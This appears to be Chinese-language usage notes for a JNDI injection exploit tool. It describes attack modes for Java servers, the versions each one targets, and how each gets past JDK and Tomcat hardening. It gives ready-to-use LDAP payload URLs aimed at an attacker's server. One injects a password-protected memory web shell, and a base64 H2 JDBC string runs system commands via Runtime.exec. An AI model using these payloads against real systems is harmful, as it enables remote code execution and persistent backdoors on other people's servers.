JNDI injection payload 的**Gadget与Payload不区分大小写**。

```
对于 JNDI injection payload 是这一处的说明 ----+ 
                                              |
jndi:ldap://127.0.0.1:1389/TomcatBypass <-----+  /M-EX-MS-TSMSFromJMXS/shell/LXB3IDEyMzQ1Ng==
```

# Basic

引用远程类加载方式打入。

Oracle JDK 11.0.1, 8u191, 7u201, and 6u211及以后的版本，为了限制LDAP协议的JNDI利用，将系统属性com.sun.jndi.ldap.object.trustURLCodebase的默认值设置为false，即默认不允许LDAP从远程地址加载objectfactory类。

# TomcatBypass

本地工厂类加载方式打入

9.0.63后forceString选项已作为安全强化措施删除。
tomcat-embed-core || tomcat-catalina <= 9.0.62 （Spring Boot Starter Tomcat <= 2.6.7）可用。

# Deserialization

通过反序列化触发 gadget。

# GroovyBypass

通过 groovy.lang.GroovyShell 来构造命令执行。

# WebsphereBypass

通过 com.ibm.ws.client.applicationclient.ClientJ2CCFFactory 构造类加载。

# jdbcBypass1

可选factoryType
```
org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory
org.apache.tomcat.dbcp.dbcp.BasicDataSourceFactory
org.apache.commons.dbcp2.BasicDataSourceFactory
org.apache.commons.dbcp.BasicDataSourceFactory
com.alibaba.druid.pool.DruidDataSourceFactory
org.apache.tomcat.jdbc.pool.DataSourceFactory
```

通过H2 Payload来构造JS代码执行

```示例
ldap://127.0.0.1:1389/jdbcbypass1/org.h2.Driver/org.apache.tomcat.jdbc.pool.DataSourceFactory/base64/amRiYzpoMjptZW06dGVzdGRiO1RSQUNFX0xFVkVMX1NZU1RFTV9PVVQ9MztJTklUPUNSRUFURSBBTElBUyBFWEVDIEFTICd2b2lkIGNtZF9leGVjKFN0cmluZyBjbWQpIHRocm93cyBqYXZhLmxhbmcuRXhjZXB0aW9uIHtSdW50aW1lLmdldFJ1bnRpbWUoKS5leGVjKGNtZClcO30nXDtDQUxMIEVYRUMgKCdjYWxjJylcOw==
```

# jdbcBypass2

# ldap2rmi

通过设置javaRemoteLocation来使用com.sun.jndi.ldap.Obj#decodeRmiObject还原Factory对象，从ldap转换成rmi进行绕过

```示例
ldap://127.0.0.1:1389/ldap2rmi/rmi参数
```


